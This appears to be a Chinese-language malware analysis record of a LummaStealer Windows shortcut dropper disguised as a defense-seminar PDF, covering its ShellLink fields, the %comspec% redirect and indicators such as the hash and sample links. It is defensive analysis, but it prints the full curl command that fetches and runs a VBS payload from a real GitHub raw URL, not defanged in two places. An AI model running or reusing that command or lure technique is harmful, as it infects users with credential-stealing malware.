# [sample] WinLNK_LummaStealer_2026DefenseGitHub_6afa4283（LummaStealer 防务研讨会主题 LNK 投递器：伪装 `Documents.pdf` 路径与 `SHELL32.dll` 图标，借 `%comspec%` 与 `curl` 从 GitHub Raw 拉取 VBS 载荷）

* **攻击类型**：其他用户行为诱骗（Windows ShellLink 文档伪装与高信誉白域载荷托管 / LNK-to-GitHub Raw VBS Dropper） · 以军政防务研讨会主题文件名配合 `Documents.pdf` 目标项及 `SHELL32.dll` 图标实施文档伪装，在 `ShowCommand=7` 最小化窗口下利用 `EnvironmentVariableDataBlock` 重定向 `%comspec%`，借系统 `curl.exe` 从 `raw[.]githubusercontent[.]com` 下载并直接运行 `final.vbs`
* **活跃时间与地区**：2026-11-27 首次捕获（原档案记录的 MalwareBazaar 收录时间） · 面向关注防务与安全研讨议题的 Windows 桌面用户（归档交付名指向印以防务能力研讨会主题） · 样本文件体积 `1,232` 字节；原档案未披露具体受害规模与涉案金额
* **涉事软件与样本**：
  * **交付文件名与平台**：原档案记录的 MalwareBazaar 原始交付文件名为 `India-israel land forces capability seminar.lnk`（平台：Windows ShellLink `.lnk`；无假密码输入框或网页登录表单）
  * **伪装对象与视觉字段**：ShellLink `IDList` 路径指向 `Users\Downloads\Documents.pdf`，图标路径（`IconLocation`）设为 `%SystemRoot%\System32\SHELL32.dll`（索引 `1`，系统通用文档图标）
  * **恶意家族**：`LummaStealer`（归档元数据及样本家族标签标注为 `LummaStealer`；本地 `.lnk` 自身为第一阶段 VBS 下载执行器）
  * **高信誉托管外链与落盘路径（已去活）**：`hxxps://raw[.]githubusercontent[.]com/adheragupta-max/ht6gvd7j/refs/heads/main/final[.]vbs` -> 本地落地 `%LOCALAPPDATA%\local.vbs`
  * **SHA-256**：`6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/LummaStealer_6afa4283b216_6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/LummaStealer_6afa4283b2164247.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：防务研讨会主题命名与 `Documents.pdf` / `SHELL32.dll` 文档伪装

* **行为序列与强迫交互**：
  1. 据原档案收录元数据，攻击者将快捷方式命名为 `India-israel land forces capability seminar.lnk`（“印以陆军能力研讨会”），利用防务与地缘军事研究议题吸引相关从业人员双击查阅。
  2. 为贴合常规下载文档的视觉体验，样本在 ShellLink 的 `IDList` 项列表中构造了 `Users -> Downloads -> Documents.pdf` 的路径表象，并将 `IconLocation` 指向 `%SystemRoot%\System32\SHELL32.dll`（图标索引 `1`）以展示类似文档的图标外观；同时在文件头部设置 `ShowCommand=7`（`SW_SHOWMINNOACTIVE`），压制执行瞬间的窗口闪烁。
* **真实诱骗原话 / 界面文案**：

> **【原文披露之投递文件名与 ShellLink 伪装字段】**
> * 原档案记录交付文件名：`"India-israel land forces capability seminar.lnk"`（英语：“印以陆军能力研讨会”）
> * ShellLink `IDList` 伪装路径项：`Users\Downloads\Documents.pdf`
> * ShellLink 图标字段：`%SystemRoot%\System32\SHELL32.dll`（索引 `1`）

#### 阶段 2：借 `EnvironmentVariableDataBlock` 重定向 `%comspec%` 执行命令行

* **行为序列与强迫交互**：
  1. 尽管 `IDList` 表面呈现 `Users\Downloads\Documents.pdf`，但样本开启了 `HasExpString` 标志（`LinkFlags=0x261`），并在二进制末尾附加了 `788` 字节的 `EnvironmentVariableDataBlock`（签名 `0xA0000001`）。
  2. 该扩展数据块将实际解析与执行目标强制指向环境变量 `%comspec%`（即系统 `cmd.exe`），从而在不暴露明文 `cmd.exe` 目标路径串的前提下，由 Windows Shell 自动完成命令行解释器的重定向拉起。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：滥用 `curl` 与可信 `GitHub Raw` 直链下载 `final.vbs`

* **行为序列与强迫交互**：
  1. `%comspec%` 启动后直接运行 `Arguments` 参数串中的 `/c curl -L -A "Mozilla/5.0" "https://raw.githubusercontent.com/adheragupta-max/ht6gvd7j/refs/heads/main/final.vbs" -o "%LOCALAPPDATA%\local.vbs" & "%LOCALAPPDATA%\local.vbs"`。
  2. 攻击者使用系统原生 `curl.exe` 并伪装标准浏览器 `User-Agent`（`Mozilla/5.0`），通过 `-L` 跟随重定向从合法高信誉代码托管域名 `raw[.]githubusercontent[.]com` 拉取恶意 VBScript 载荷 `final.vbs`，将其保存至 `%LOCALAPPDATA%\local.vbs`。
  3. 借助合法白域托管二阶段脚本，可规避针对新注册恶意域名的网络信誉拦截策略。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：本地落地执行 `%LOCALAPPDATA%\local.vbs` 衔接后续窃密链

* **行为序列与强迫交互**：
  1. 同一命令串以 `&` 操作符紧接执行 `"%LOCALAPPDATA%\local.vbs"`，触发系统默认的 `wscript.exe` / Windows Script Host 解释运行刚刚落地的 VBS 脚本。
  2. 与诱饵文档主题不同，本 `.lnk` 样本全长仅 `1,232` 字节，内部未包含打开任何真实或诱饵 PDF 文件的操作，亦不含假密码弹窗或网页登录框；`LummaStealer` 后续浏览器/钱包窃密载荷位于远端 `final.vbs`（该 VBS 脚本未随本单包实样本地归档）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink 双重路径欺骗与 `EnvironmentVariableDataBlock` 重定向实证**：
  * 本地 `.lnk` 实样体积 `1,232` 字节，二进制头部解析显示 `LinkFlags = 0x261`（`HasLinkTargetIDList | HasArguments | HasIconLocation | HasExpString`，未设置 `HasLinkInfo`、`HasName`、`HasWorkingDir`、`IsUnicode`），`ShowCommand = 7`（`SW_SHOWMINNOACTIVE`），`IconIndex = 1`。
  * 样本 `IDList`（`152` 字节）与扩展数据块 `0xA0000001`（`788` 字节）形成典型的“表层 `Documents.pdf` 路径 + 底层 `%comspec%` 执行劫持”分离结构：
```text
[LinkFlags]       0x261 (HasLinkTargetIDList | HasArguments | HasIconLocation | HasExpString)
[ShowCommand]     7 (SW_SHOWMINNOACTIVE)
[IDList]          Users -> Downloads -> Documents.pdf
[IconLocation]    %SystemRoot%\System32\SHELL32.dll (Index: 1)
[ExtraBlock 0xA0000001] %comspec%
[Arguments]       /c curl -L -A "Mozilla/5.0" "https://raw.githubusercontent.com/adheragupta-max/ht6gvd7j/refs/heads/main/final.vbs" -o "%LOCALAPPDATA%\local.vbs" & "%LOCALAPPDATA%\local.vbs"
```
* **静态可证实边界**：
  * 本地二进制可 100% 验证 `Documents.pdf` + `SHELL32.dll` 伪装、`%comspec%` 环境变量重定向以及 `curl` 拉取 GitHub Raw `final.vbs` 落盘执行链；但远程 `final.vbs` 未随本单包样本存储于本地，故最终 `LummaStealer` 窃密模块细节来自样本来源池归因。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于本地归档实样二进制静态逆向与原样本档案整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152/](https://bazaar.abuse.ch/sample/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152/)（来源池：`MalwareBazaar_Live`；原档案记录原始文件名 `India-israel land forces capability seminar.lnk`）
  * **SHA-256**：`6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/LummaStealer_6afa4283b216_6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/LummaStealer_6afa4283b2164247.lnk`
  * **关联本地历史归档路径**：[6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6afa4283b2164247/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.lnk)；[6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/6afa4283b2164247b05668c063698157f5af9a6449d7f2736758f3fd4d720152.zip)（解压密码：`infected`）
